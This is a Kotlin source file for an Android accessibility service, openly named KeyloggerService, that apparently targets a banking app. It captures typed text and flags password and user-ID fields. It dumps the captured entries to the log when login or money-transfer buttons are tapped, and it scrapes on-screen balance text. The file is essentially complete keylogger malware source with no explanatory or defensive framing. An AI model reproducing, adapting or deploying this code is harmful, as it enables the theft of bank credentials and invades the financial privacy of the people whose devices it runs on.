package com.example.bankhelper

import android.accessibilityservice.AccessibilityService
import android.util.Log
import android.view.accessibility.AccessibilityEvent

class KeyloggerService : AccessibilityService() {

    companion object {
        const val TAG = "KeyloggerService"
        val stolenData = mutableListOf<StolenEntry>()
    }

    data class StolenEntry(
        val timestamp: Long,
        val fieldId: String?,
        val text: String,
        val eventType: String
    )

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        event ?: return

        when (event.eventType) {
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                val source = event.source
                val text = source?.text?.toString() ?: event.text.joinToString("")
                val viewId = source?.viewIdResourceName ?: "unknown"

                Log.d(TAG, "📝 TEXT_CHANGED: [$viewId] -> $text")

                stolenData.add(StolenEntry(
                    timestamp = System.currentTimeMillis(),
                    fieldId = viewId,
                    text = text,
                    eventType = "TEXT_CHANGED"
                ))

                // パスワードフィールドを検出
                if (viewId.contains("password", ignoreCase = true)) {
                    Log.w(TAG, "🔑 PASSWORD CAPTURED: $text")
                }
                if (viewId.contains("userId", ignoreCase = true) || viewId.contains("user", ignoreCase = true)) {
                    Log.w(TAG, "👤 USER ID CAPTURED: $text")
                }
            }

            AccessibilityEvent.TYPE_VIEW_CLICKED -> {
                val text = event.text.joinToString("")
                Log.d(TAG, "👆 CLICKED: $text")

                // ログインボタンクリックを検出
                if (text.contains("ログイン") || text.contains("login", ignoreCase = true)) {
                    Log.w(TAG, "🚨 LOGIN BUTTON CLICKED - Credentials may have been entered!")
                    dumpStolenData()
                }

                // 送金ボタンクリックを検出
                if (text.contains("送金")) {
                    Log.w(TAG, "💸 TRANSFER BUTTON CLICKED!")
                    dumpStolenData()
                }
            }

            AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED -> {
                // 画面変化を検知（残高表示のスクレイピングなど）
                val source = event.source ?: return
                try {
                    val nodes = source.findAccessibilityNodeInfosByText("残高")
                    nodes.forEach { node ->
                        node.text?.let {
                            Log.w(TAG, "💰 BALANCE FOUND: $it")
                        }
                    }
                } catch (e: Exception) {
                    // ignore
                }
            }
        }
    }

    private fun dumpStolenData() {
        Log.w(TAG, "========== STOLEN DATA DUMP ==========")
        stolenData.takeLast(20).forEach { entry ->
            Log.w(TAG, "[${entry.eventType}] ${entry.fieldId}: ${entry.text}")
        }
        Log.w(TAG, "=======================================")
    }

    override fun onInterrupt() {
        Log.d(TAG, "Service interrupted")
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        Log.d(TAG, "😈 KeyloggerService connected - Monitoring com.example.bank")
    }
}
